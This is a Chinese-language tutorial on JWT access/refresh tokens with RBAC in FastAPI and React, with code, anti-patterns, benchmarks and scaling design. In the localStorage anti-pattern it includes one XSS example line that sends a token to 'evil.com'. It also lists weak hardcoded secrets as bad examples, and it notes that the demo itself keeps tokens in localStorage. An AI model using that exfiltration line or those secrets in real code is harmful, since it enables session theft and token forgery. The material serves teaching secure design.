# JWT + RBAC 鉴权

## 1. 这个场景在生产中要解决什么问题

- **谁能用** —— 用户身份识别(认证 Authentication)
- **能用什么** —— 资源访问控制(授权 Authorization)
- **状态在哪存** —— 服务器是否要保存 session?多实例如何共享?
- **被盗了怎么办** —— token 泄露后能否快速吊销?

## 2. 候选方案对比

| 方案 | 状态 | 横向扩展 | 吊销 | 适合场景 |
|------|------|----------|------|----------|
| Session + Cookie | 有状态(服务端存) | 需 Redis 共享 session | 即时,删 session 即可 | 单体 / 同域 Web |
| 纯 JWT (无 refresh) | 无状态 | 天然 | 难,token 过期前一直有效 | 短生命周期、低敏感 |
| **JWT (access + refresh)** | 半无状态 | 友好 | refresh 可吊销,access 通过短过期限制损失 | **多数现代后端 ✅** |
| OAuth2 / OIDC | 第三方授权 | 友好 | 依赖 IdP | 开放平台、SSO |

本 Demo 选「**access 15min + refresh 7d + 白名单**」:access 无状态做高性能校验,refresh 走 Redis 白名单做可控吊销。

## 3. 本 Demo 的实现

### 整体流程

```mermaid
sequenceDiagram
    autonumber
    participant B as 浏览器
    participant API as FastAPI
    participant DB as DB
    participant R as Redis (refresh 白名单)

    B->>API: 用户名 / 密码 (POST /login)
    API->>DB: 校验
    API->>R: SETEX refresh:wl:&#123;jti&#125; → user_id
    API-->>B: access(15m) + refresh(7d)

    Note over B,API: 业务请求
    B->>API: Authorization: Bearer <access>
    API-->>B: 200 OK

    Note over B,API: access 过期
    API-->>B: 401
    B->>API: POST /refresh { refresh_token }
    API->>R: 校验 jti 是否在白名单
    API->>R: DEL 旧 jti
    API->>R: SETEX 新 jti
    API-->>B: 新 access + 新 refresh<br/>(refresh 旋转完成)
```

### 后端核心代码

**密码哈希(bcrypt)**:

```python
def hash_password(plain: str) -> str:
    pw = plain.encode("utf-8")[:72]  # bcrypt 限制 72 字节
    return bcrypt.hashpw(pw, bcrypt.gensalt()).decode("utf-8")
```

**双 token 签发**:

```python
def create_access_token(user_id, roles, perms):
    payload = {
        "sub": str(user_id), "typ": "access",
        "roles": roles, "perms": perms,
        "exp": int((now + timedelta(minutes=15)).timestamp()),
    }
    return jwt.encode(payload, SECRET, algorithm="HS256")

async def create_refresh_token(user_id):
    jti = uuid.uuid4().hex
    token = jwt.encode({"sub": str(user_id), "typ": "refresh",
                        "jti": jti, "exp": ...}, SECRET, algorithm="HS256")
    await redis.setex(f"refresh:wl:{jti}", 7*24*3600, str(user_id))  # 白名单
    return token
```

**refresh 旋转**(每次 refresh 都换新对,旧的立刻作废,防重放):

```python
@router.post("/refresh")
async def refresh(payload):
    data = decode_token(payload.refresh_token)
    if not await is_refresh_valid(data["jti"]): raise 401
    await revoke_refresh(data["jti"])      # ← 关键: 删旧 jti
    new_access = create_access_token(...)
    new_refresh = await create_refresh_token(...)  # ← 写新 jti
    return TokenPair(...)
```

**RBAC 三表 + 权限依赖工厂**:

```python
def require_permission(code: str):
    async def _checker(current = Depends(get_current_user)):
        if not current.has_permission(code):
            raise HTTPException(403, f"缺少权限: {code}")
        return current
    return _checker

# 使用
@router.post("/seckill/join", dependencies=[Depends(require_permission("seckill:join"))])
```

### 核心代码逐行注释

下面把三段最关键的代码展开，每行注释说明「为什么这么写」，而不仅仅是「写了什么」。

#### JWT 签发（access token）

```python
def create_access_token(
    user_id: int,
    roles: list[str],
    perms: list[str],
    now: datetime | None = None,
) -> str:
    now = now or datetime.utcnow()           # 允许测试注入固定时间，防止时区歧义用 UTC
    payload = {
        "sub": str(user_id),                 # sub = subject，JWT 标准字段；转 str 避免数字类型在不同库反序列化不一致
        "typ": "access",                     # 自定义 typ 字段，用于在 decode 后区分 access / refresh，防止 refresh token 被当 access 用
        "roles": roles,                      # 写入角色列表，前端渲染菜单用；不写也可以，但减少一次 DB 查询
        "perms": perms,                      # 写入权限码列表，后端 require_permission() 直接读 payload，避免每次请求查 DB
        "iat": int(now.timestamp()),         # issued at，记录签发时间，便于审计和调试，部分库强制要求
        "exp": int(                          # exp 必须是 Unix timestamp（整数），不是 ISO 字符串；这里显式转 int 防止 float 精度问题
            (now + timedelta(minutes=15))    # 15 分钟：短到泄露损失可控，长到不会频繁打扰用户刷新
            .timestamp()
        ),
        "jti": uuid.uuid4().hex,             # access token 也带 jti，未来若需要实时吊销（如改密码），可加黑名单对比
    }
    return jwt.encode(                       # PyJWT encode 返回 str（v2.x），旧版返回 bytes，注意版本
        payload,
        settings.JWT_SECRET,                 # secret 从配置读取，不硬编码；生产用 32 字节以上随机串
        algorithm="HS256",                   # HS256 = HMAC-SHA256；对称签名，secret 同时用于签发和验证，适合单后端
    )
```

#### refresh token 旋转（防重放攻击）

```python
@router.post("/refresh")
async def refresh_token_endpoint(
    payload: RefreshRequest,
    redis: Redis = Depends(get_redis),
    db: AsyncSession = Depends(get_db),
) -> TokenPairResponse:
    # --- 第一步：解码 & 基础校验 ---
    try:
        data = jwt.decode(
            payload.refresh_token,
            settings.JWT_SECRET,
            algorithms=["HS256"],
            options={"require": ["sub", "jti", "exp", "typ"]},  # 强制要求这些字段，缺少任何一个直接报错，防止伪造最小 payload
        )
    except jwt.ExpiredSignatureError:
        raise HTTPException(401, "refresh token 已过期，请重新登录")   # 过期单独报，前端可做精确提示
    except jwt.PyJWTError:
        raise HTTPException(401, "token 非法")                        # 签名错误 / 格式错误统一 401，不透露具体原因（防探测）

    if data.get("typ") != "refresh":                                  # 防止攻击者用 access token 来调 /refresh，绕过 typ 校验
        raise HTTPException(401, "token 类型错误")

    jti = data["jti"]
    user_id = data["sub"]

    # --- 第二步：白名单校验（原子操作） ---
    stored_uid = await redis.get(f"refresh:wl:{jti}")                 # O(1) 查 Redis；key 不存在说明已被旋转或手动吊销
    if stored_uid is None:
        # 同一个 jti 被使用第二次，说明旧 token 已旋转后仍在流通 ——
        # 这是 refresh token 泄露后被攻击者复用的信号，必须立即踢出该用户所有 session
        await revoke_all_user_sessions(user_id, redis)                # 删除 refresh:wl:{user_id}:* 全部 key
        raise HTTPException(401, "检测到 token 重放，已强制登出所有设备")

    if stored_uid.decode() != user_id:                                # 防止 jti 碰撞（理论极小概率）或 Redis 数据被篡改
        raise HTTPException(401, "token 所有者不匹配")

    # --- 第三步：旋转（先删后写，保证原子性） ---
    pipe = redis.pipeline()                                           # pipeline = 批量发送，减少 RTT；此处顺序执行，非事务
    pipe.delete(f"refresh:wl:{jti}")                                  # 删旧 jti：此后旧 refresh token 立即失效，即使被攻击者截获也无法使用
    new_jti = uuid.uuid4().hex
    pipe.setex(
        f"refresh:wl:{new_jti}",
        7 * 24 * 3600,                                                # 新 jti TTL = 7 天，与 token exp 保持一致，避免 Redis 残留垃圾 key
        user_id,
    )
    await pipe.execute()                                              # 两条命令一次往返发出；若中间崩溃，旧 jti 仍有效，客户端重试不会丢失 session

    # --- 第四步：签发新对 ---
    user = await get_user_with_permissions(db, user_id)               # 重新从 DB 查权限：若管理员在 refresh 间隔内改了权限，新 token 立即生效
    new_access = create_access_token(user.id, user.roles, user.perms)
    new_refresh = _sign_refresh_token(user.id, new_jti)               # jti 已经写入 Redis，这里只做签名，不再操作 Redis
    return TokenPairResponse(access_token=new_access, refresh_token=new_refresh)
```

#### RBAC 依赖注入（权限工厂函数）

```python
def require_permission(code: str):
    """
    返回一个 FastAPI Depends 可用的异步函数。
    使用工厂模式而不是类，是因为 FastAPI 对 Depends 的缓存粒度是「函数对象」，
    同一个 code 每次调用工厂都是新函数对象，但 FastAPI 在同一请求内缓存
    get_current_user 的结果，所以不会重复查 DB / 解码 token。
    """
    async def _permission_checker(
        current_user: CurrentUser = Depends(get_current_user),   # get_current_user 解码 token、验证签名、返回用户对象
    ) -> CurrentUser:
        if code not in current_user.permissions:                  # 直接在内存里做集合查找，O(1)，不查 DB
            raise HTTPException(
                status_code=403,
                detail=f"缺少权限: {code}",                       # 返回具体缺少的权限码，方便前端/运维排查；生产可改为通用提示
                headers={"X-Required-Permission": code},          # 非标准 header，方便 API Gateway 日志过滤
            )
        return current_user                                       # 返回 user，下游 handler 可以直接用，不必重复 Depends(get_current_user)
    _permission_checker.__name__ = f"require_{code}"             # 修改函数名，让 FastAPI OpenAPI 文档里的依赖名称更易读
    return _permission_checker

# 调用侧：权限码即文档，一眼知道这个接口需要什么权限
@router.delete(
    "/users/{uid}",
    dependencies=[Depends(require_permission("user:delete"))],   # 纯鉴权，不需要 user 对象时用 dependencies=[]
)
async def delete_user(uid: int, db: AsyncSession = Depends(get_db)):
    ...

@router.patch(
    "/users/{uid}/role",
)
async def update_user_role(
    uid: int,
    body: RoleUpdateBody,
    current: CurrentUser = Depends(require_permission("user:role:write")),  # 需要 user 对象时直接赋值
    db: AsyncSession = Depends(get_db),
):
    ...
```

### 前端核心代码

**axios 静默续期 + 并发去重**:

```ts
let refreshing: Promise<string | null> | null = null;
const queue: ((t: string | null) => void)[] = [];

client.interceptors.response.use(undefined, async (error) => {
  if (status === 401 && !original._retried) {
    original._retried = true;
    if (!refreshing) {
      refreshing = doRefresh().finally(() => { refreshing = null; });
      const t = await refreshing;
      queue.splice(0).forEach(cb => cb(t));   // 唤醒等待队列
      // 重放当前请求...
    } else {
      // 已有 refresh 在跑,加入队列等结果
      return new Promise(resolve => queue.push(...));
    }
  }
});
```

**路由守卫 + 动态菜单**:

```tsx
function RequirePermission({ code, children }) {
  const user = useAuthStore(s => s.user);
  if (!user?.permissions.includes(code)) return <Navigate to="/" />;
  return <>{children}</>;
}

// 菜单按 permissions 过滤
const items = MENU.filter(m => !m.permission || user?.permissions.includes(m.permission));
```

---

## 3.5 错误案例 & 反模式

下面列举 5 个生产环境真实踩过的坑，每个都说明「错在哪」「如何正确做」。

### 反模式 1：只用 access token，不用 refresh token

**错误做法**

```python
# 签发一个长期有效的单 token，简单省事
token = jwt.encode({"sub": user_id, "exp": now + timedelta(days=30)}, SECRET)
```

**为什么有问题**

JWT 是无状态的，服务端没有保存任何东西，这意味着**一旦签发就无法主动作废**。如果用户账号被盗、管理员封号、用户主动注销，该 token 在 30 天内仍然完全有效。你唯一的选择是改 SECRET（让所有用户同时失效），或者维护一张黑名单（此时无状态的优势就消失了）。

**正确做法**

- access token 设 15 分钟，泄露损失窗口小
- refresh token 存 Redis 白名单，封号时 `DEL refresh:wl:*` 即可立刻踢出
- 改密码等高危操作后，服务端主动清除该用户所有 refresh key

---

### 反模式 2：refresh token 不旋转（泄露后永久有效）

**错误做法**

```python
@router.post("/refresh")
async def refresh(payload):
    data = decode_token(payload.refresh_token)
    # 只校验 jti 是否在白名单，但不删除、不换新
    if not await redis.exists(f"refresh:wl:{data['jti']}"):
        raise HTTPException(401)
    # 直接签新 access，refresh 原封不动
    return {"access_token": create_access_token(...)}
```

**为什么有问题**

攻击者截获一次 refresh token 后，可以无限次使用，直到用户手动登出或 7 天自然过期。网络抓包、中间件日志泄露、前端 XSS 都可能导致 refresh token 外泄，不旋转等于给攻击者一把永久后门。

**正确做法**

每次调用 `/refresh`，必须「删旧写新」：

```python
await redis.delete(f"refresh:wl:{old_jti}")      # 旧的立刻失效
new_jti = uuid.uuid4().hex
await redis.setex(f"refresh:wl:{new_jti}", TTL, user_id)   # 新的写入
```

更进一步：如果检测到「同一个旧 jti 被使用了两次」（第一次合法旋转后 key 已不存在，第二次来访说明有重放），立刻吊销该用户全部 session。

---

### 反模式 3：权限信息写在 token 里但不更新（RBAC 改了权限要重新登录才生效）

**错误做法**

```python
# 登录时把权限写进 access token
payload = {"sub": user_id, "perms": ["order:read", "order:write"], "exp": ...}
# 后来管理员在后台撤销了 order:write 权限
# 但用户的 access token 还有 14 分钟才过期，这 14 分钟内仍然能写订单
```

**为什么有问题**

access token 是无状态的，服务端不查 DB，完全信任 token 里的 `perms` 字段。权限变更在 DB 里即时生效，但 token 里的副本要等到过期才「失效」。15 分钟的窗口在大部分场景可以接受，但在权限敏感的系统（如金融、医疗）不可接受。

**正确做法（按敏感程度分级）**

| 场景 | 做法 |
|------|------|
| 普通中后台 | 接受 15 分钟延迟，权限变更后提示用户重新登录 |
| 敏感操作 | 每次请求从 DB/缓存实时查权限（牺牲一点性能） |
| 高安全要求 | access token 缩短到 1-2 分钟，用 Redis 缓存权限（TTL=1min），兼顾性能和实时性 |

refresh 时重新从 DB 加载权限，可以将权限生效延迟压到「下一次 refresh 周期」（15 分钟），这是本 Demo 的做法。

---

### 反模式 4：access token 存 localStorage，被 XSS 直接偷走

**错误做法**

```ts
// 登录成功后
localStorage.setItem("access_token", response.data.access_token);
localStorage.setItem("refresh_token", response.data.refresh_token);

// 攻击者只需要注入一行 JS
fetch("https://evil.com/steal?t=" + localStorage.getItem("access_token"))
```

**为什么有问题**

`localStorage` 可以被同源的任何 JS 读取。只要页面存在 XSS 漏洞（第三方 SDK、CDN 被投毒、富文本 XSS），攻击者就能拿到完整的 token 对，包括 refresh token，从而获得长达 7 天的访问权限。

**正确做法（分层防御）**

```
access token  → 存内存（JS 变量 / Zustand store）
                优点：页面刷新即清除，XSS 无法持久化
                缺点：刷新页面需要用 refresh token 重新获取

refresh token → 存 httpOnly + Secure + SameSite=Strict Cookie
                优点：JS 完全无法读取，XSS 无法偷走
                缺点：需要后端配合，且要处理 CSRF（用 SameSite=Strict 基本解决）
```

本 Demo 为了演示方便将两者都存在 localStorage，**生产环境请务必切换到上述方案**。

---

### 反模式 5：使用 HS256 但 secret 太短或固定（可暴力破解）

**错误做法**

```python
# 常见错误：secret 来自配置文件默认值，从未修改
JWT_SECRET = "secret"               # 4 字节，分钟级暴力破解
JWT_SECRET = "my-app-secret-key"   # 16 字节，字典攻击可破
JWT_SECRET = "changeme"            # 更糟，是已知常见弱密钥
```

**为什么有问题**

HS256 是对称签名，任何知道 secret 的人都能伪造任意 token。如果 secret 太短，攻击者可以：
1. 离线暴力破解：拿到一个合法 token，尝试所有可能的 secret，直到签名验证通过
2. 字典攻击：hashcat 等工具内置常见密码字典，"secret"、"password" 等毫秒级破解

**正确做法**

```python
import secrets
# 生成 32 字节（256 位）随机 secret，熵值足够抵抗暴力破解
JWT_SECRET = secrets.token_hex(32)   # 示例：a3f8c2...（64 字符十六进制）
```

- secret 长度不低于 32 字节（256 位）
- 每个环境（dev/staging/prod）使用不同 secret
- 通过环境变量或 Secret Manager 注入，不写入代码库
- 定期轮换（配合 kid 机制，见「系统设计延伸」章节）
- 如果是多团队场景，考虑改用 RS256（非对称），签名 private key 只在后端，验证 public key 可以公开分发

---

## 3.6 性能基准

理解各个操作的耗时数量级，对架构决策至关重要。

### JWT 验证 vs Session 查 Redis

| 操作 | 耗时 | 说明 |
|------|------|------|
| JWT 签名验证（HS256） | 10–50 µs | 纯内存 HMAC 运算，不涉及 I/O |
| JWT 解码 + 字段读取 | 额外 5–15 µs | JSON 反序列化 + 字典查找 |
| Session 查 Redis（本机） | 0.1–0.5 ms | loopback 网络，延迟极低 |
| Session 查 Redis（同机房） | 1–3 ms | 千兆网内网 RTT |
| Session 查 Redis（跨机房） | 5–20 ms | 机房间专线 RTT |
| Session 查 MySQL（有索引） | 1–5 ms | 磁盘 I/O + 网络 |

**结论**：JWT 在单请求验证上比 Redis Session 快 20–100 倍。在 QPS 高的接口（如秒杀资格校验），这个差距会被放大。但 JWT 的代价是权限更新延迟，需要根据业务权衡。

### bcrypt 哈希耗时

```
bcrypt cost=10 :  ~100 ms
bcrypt cost=12 :  ~300 ms   ← 本 Demo 使用
bcrypt cost=14 :  ~1200 ms
bcrypt cost=16 :  ~5000 ms
```

bcrypt 的慢是**刻意设计**的：

- 攻击者暴力破解 1 亿个候选密码，在 cost=12 下需要 3000 万秒（约 347 天），而不是几秒钟
- 用户每次登录只哈希一次，300ms 是可接受的 UX 代价
- CPU 性能提升时，可以调高 cost，保持「计算量随硬件升级」的自适应性
- 注意：bcrypt 有 72 字节输入限制，超出部分被截断，长密码前应先做 SHA-256 再喂给 bcrypt

```python
# 生产建议：超长密码的安全处理
import hashlib, bcrypt

def hash_password_safe(plain: str) -> str:
    # 先 SHA-256，输出固定 32 字节，再 base64，避免 bcrypt 截断问题
    sha = hashlib.sha256(plain.encode()).hexdigest()
    return bcrypt.hashpw(sha.encode(), bcrypt.gensalt(rounds=12)).decode()
```

### fakeredis vs 真 Redis

| 操作 | fakeredis（内存） | 真 Redis（本机） | 真 Redis（同机房） |
|------|-----------------|-----------------|-------------------|
| GET | < 0.1 ms | 0.3–0.8 ms | 1–3 ms |
| SET / SETEX | < 0.1 ms | 0.3–0.8 ms | 1–3 ms |
| DEL | < 0.1 ms | 0.3–0.8 ms | 1–3 ms |
| Pipeline（10 条命令） | < 0.2 ms | 0.5–1 ms | 1–4 ms |

**fakeredis 用途**：单元测试 / 本地开发时替代真 Redis，行为完全兼容，速度快一个数量级，且无需启动 Redis 进程。

```python
# conftest.py：测试时自动注入 fakeredis
import fakeredis.aioredis

@pytest.fixture
async def redis():
    r = fakeredis.aioredis.FakeRedis()
    yield r
    await r.aclose()
```

### 登录接口整体耗时拆解（cost=12 bcrypt）

```
登录接口总耗时 ≈ 320 ms
  ├── 密码哈希验证（bcrypt）  : 300 ms  (94%)
  ├── DB 查用户               :   5 ms
  ├── Redis SETEX             :   2 ms
  ├── JWT 签发（×2）          : < 1 ms
  └── 序列化 / 网络           :   5 ms
```

登录接口的瓶颈完全在 bcrypt，这是正确的。如果发现登录接口响应时间是毫秒级，说明 bcrypt cost 太低，存在安全风险。

---

## 3.7 系统设计延伸：如果 DAU 1000 万

当系统从 Demo 规模扩展到千万 DAU，鉴权模块需要面对的挑战完全不同。

### 多数据中心：JWT 无状态天然支持水平扩展

JWT 验证是纯计算操作，不依赖任何共享状态：

```
数据中心 A（上海）                数据中心 B（北京）
┌─────────────────────┐          ┌─────────────────────┐
│  API 集群            │          │  API 集群            │
│  ┌──┐ ┌──┐ ┌──┐    │          │  ┌──┐ ┌──┐ ┌──┐    │
│  │A1│ │A2│ │A3│    │          │  │B1│ │B2│ │B3│    │
│  └──┘ └──┘ └──┘    │          │  └──┘ └──┘ └──┘    │
│  每个实例独立验证 JWT │          │  每个实例独立验证 JWT │
└─────────────────────┘          └─────────────────────┘
```

任何一个实例拿到 access token，只需要知道 JWT_SECRET 就能验证，**无需跨数据中心通信**。这是 JWT 在分布式场景最大的优势。

对比 Session 方案：每次请求都需要查 Redis，跨数据中心 Session 共享面临一致性 vs 延迟的两难选择。

### refresh 白名单用 Redis Cluster

千万 DAU 场景下，refresh token 白名单的规模估算：

```
DAU = 1000 万
每个用户平均 2 台设备同时在线
每个 key 占用内存 ≈ 100 字节（key + value + Redis 元数据）

白名单总大小 = 1000万 × 2 × 100B ≈ 2 GB
```

2 GB 单机 Redis 完全可以承载，但需要考虑高可用和容灾：

```
推荐架构：Redis Cluster（3 主 3 从）

key 设计：
  refresh:wl:{jti}         → user_id （按 jti 查，O(1)）
  user:{user_id}:sessions  → Set of jti （按用户查，用于踢出所有设备）

TTL 管理：
  refresh:wl:{jti}         TTL = 7 * 24 * 3600（与 token exp 一致）
  user:{user_id}:sessions  TTL = 7 * 24 * 3600（定期刷新，避免僵尸集合）
```

```python
# 踢出用户所有设备（改密码、账号异常时调用）
async def revoke_all_sessions(user_id: int, redis: Redis):
    session_key = f"user:{user_id}:sessions"
    jtis = await redis.smembers(session_key)                    # 获取该用户所有 jti
    if jtis:
        pipe = redis.pipeline()
        for jti in jtis:
            pipe.delete(f"refresh:wl:{jti.decode()}")           # 逐一删除白名单 key
        pipe.delete(session_key)                                # 删除 session 集合本身
        await pipe.execute()
```

### 分级 secret：kid（Key ID）+ 密钥轮换

单一 secret 的问题：轮换时所有旧 token 立即失效，用户体验差（全员被迫重新登录）。

使用 `kid`（Key ID）机制可以做到平滑轮换：

```python
# 密钥仓库，可以存在配置文件、KMS、或 DB 中
KEY_STORE = {
    "v3": {"secret": "新密钥（2026-05-01启用）", "valid_until": None},       # 当前签发密钥
    "v2": {"secret": "旧密钥（2026-02-01启用）", "valid_until": "2026-08-01"},  # 旧密钥，还能验证 60 天内的 token
    "v1": {"secret": "更旧的密钥",               "valid_until": "2026-05-15"},  # 即将过期
}
CURRENT_KID = "v3"

# 签发时带上 kid
def create_access_token(user_id, roles, perms):
    payload = {"sub": str(user_id), ..., "kid": CURRENT_KID}
    return jwt.encode(payload, KEY_STORE[CURRENT_KID]["secret"], algorithm="HS256",
                      headers={"kid": CURRENT_KID})

# 验证时根据 kid 选密钥
def decode_token(token: str):
    header = jwt.get_unverified_header(token)     # 不验证签名地读 header，获取 kid
    kid = header.get("kid", "v1")
    key_info = KEY_STORE.get(kid)
    if key_info is None:
        raise ValueError("未知的 kid")
    if key_info["valid_until"] and datetime.utcnow() > datetime.fromisoformat(key_info["valid_until"]):
        raise ValueError(f"密钥 {kid} 已过期，请重新登录")
    return jwt.decode(token, key_info["secret"], algorithms=["HS256"])
```

**轮换流程**：

```
T+0:  生成 v3 密钥，加入 KEY_STORE，更新 CURRENT_KID = "v3"
         → 新签发的 token 用 v3，旧 token（kid=v2）仍能验证

T+60d: 设置 v2 的 valid_until = T+60d
         → v2 密钥失效，持有旧 token 的用户需重新登录（60 天内已自然续期）

T+90d: 从 KEY_STORE 彻底删除 v1 条目
```

### 异地登录检测：IP + 设备指纹二次验证

```python
# 登录时记录设备信息
async def record_login_context(user_id: int, request: Request, redis: Redis):
    ctx = {
        "ip": request.client.host,
        "country": geoip_lookup(request.client.host),         # 使用 MaxMind GeoIP 库
        "ua_hash": hashlib.md5(                               # 对 User-Agent 哈希，避免存储原始 UA
            request.headers.get("user-agent", "").encode()
        ).hexdigest()[:8],
        "logged_at": datetime.utcnow().isoformat(),
    }
    key = f"user:{user_id}:last_login"
    prev = await redis.get(key)
    if prev:
        prev_ctx = json.loads(prev)
        if _is_suspicious(prev_ctx, ctx):                     # 检测异常
            await trigger_second_factor(user_id, ctx)         # 触发二次验证（邮件 / 短信 / TOTP）
    await redis.set(key, json.dumps(ctx), ex=30*24*3600)      # 记录本次登录，TTL=30 天

def _is_suspicious(prev: dict, curr: dict) -> bool:
    # 国家变化（最强信号）
    if prev["country"] != curr["country"]:
        return True
    # 同一国家但 IP 大幅变化（不同城市）
    if prev["ip"] != curr["ip"] and not _same_subnet(prev["ip"], curr["ip"]):
        return True
    # 设备指纹变化（可能是新浏览器，但结合其他因素可疑）
    if prev["ua_hash"] != curr["ua_hash"] and prev["country"] != curr["country"]:
        return True
    return False
```

**设备指纹存储结构（完整多端登录管理）**：

```
Redis Key 设计：
  user:{id}:login_history        → List（最近 10 次登录记录，LPUSH + LTRIM）
  user:{id}:trusted_devices      → Set（信任设备的 ua_hash 集合）
  user:{id}:pending_2fa          → String（二次验证待确认的 token，TTL=10 min）

安全升级：
  - 新设备首次登录：发邮件确认
  - 异地登录：发短信验证码 + 邮件通知
  - 连续异地：临时冻结账号，要求人工核实
```

**完整 DAU 1000 万的鉴权架构总结**：

```
用户请求
   │
   ▼
CDN / API Gateway（限流、IP 封锁）
   │
   ▼
Load Balancer
   │
   ├── access token 校验 → 纯内存 JWT 验证，10–50µs，无状态
   │
   └── /login /refresh → Redis Cluster 操作
           ├── refresh:wl:{jti}           → O(1) 白名单查询
           ├── user:{id}:sessions         → 多端管理
           └── user:{id}:login_history    → 异地检测

密钥管理：KMS（AWS KMS / 阿里云 KMS）存 secret，本地缓存，
         每 90 天自动轮换，kid 机制保证平滑过渡
```

---

## 4. 进一步优化(生产环境清单)

- **传输安全**: refresh token 用 `httpOnly + Secure + SameSite=Strict` Cookie,前端拿不到 → 防 XSS;access 仍放内存(不入 localStorage)
- **CSRF 防御**: 配合 SameSite Cookie + 双提交 token(Double Submit Cookie)
- **token 旋转检测**: 同一 refresh 被用第二次 → 整个用户登出(检测到中间人)
- **多端登录**: refresh 白名单 key 改成 `refresh:wl:{user_id}:{jti}`,可一键踢所有端
- **审计**: 关键操作(改密码 / 改权限)记录到 audit log
- **限流**: 登录接口加 IP + 用户名双维度限流,防爆破
- **密钥轮换**: JWT secret 用 kid + 多版本,平滑切换

## 5. 面试常见追问

**Q1: 为什么不直接用 session?**
A: 无状态 JWT 适合横向扩展,任何实例都能校验,不依赖共享存储。session 在分布式下要么粘性路由要么共享 Redis,链路更长。

**Q2: access token 放 localStorage 还是 Cookie?**
A: 都不完美。localStorage 易被 XSS 偷;Cookie 易被 CSRF。生产推荐:**access 放内存(刷新即失,损失小)+ refresh 放 httpOnly Cookie**。本 Demo 为演示方便都放在 localStorage。

**Q3: refresh token 被盗了怎么办?**
A: 三层防御:
1. 短期: access 15min 限损
2. 中期: refresh 一次性(旋转),旧的用过即失效
3. 长期: 检测到「同一旧 refresh 被使用两次」 → 强制整个用户登出

**Q4: RBAC vs ABAC vs PBAC?**
A:
- **RBAC** (角色): 用户→角色→权限,本 Demo 用的,适合大部分中后台
- **ABAC** (属性): 基于用户/资源/环境属性的策略,如「只能查本部门的工单」,更灵活
- **PBAC** (策略): 用策略语言(如 OPA Rego)定义规则,适合复杂合规场景

**Q5: 权限的「数据隔离」怎么做?**
A: 不仅是「能不能调接口」,还要「能查哪些数据」:
- DB 层加 `tenant_id` / `owner_id` 列,所有查询强制过滤
- 中间件注入当前用户上下文,Repository 层自动追加 where 条件
- 高敏感数据上行级安全(Postgres RLS)

## 试试看

切换右侧 Demo Tab:
- 用 admin / user 分别登录,看菜单差异
- 调用「需要 seckill:manage 权限」的接口,看是否被 403 拦截
- 观察 access 15 分钟过期后,前端自动 refresh 续期(打开 Network)
